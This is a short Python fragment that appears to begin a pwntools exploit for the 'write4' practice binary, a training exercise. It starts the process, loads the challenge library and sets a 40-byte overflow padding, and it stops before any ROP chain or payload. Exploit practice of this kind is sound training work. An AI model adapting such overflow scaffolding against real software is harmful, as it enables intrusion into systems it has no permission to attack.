from pwn import *

p = process("./write4")
libc = ELF('./libwrite4.so')

buffer = b'a' * 40
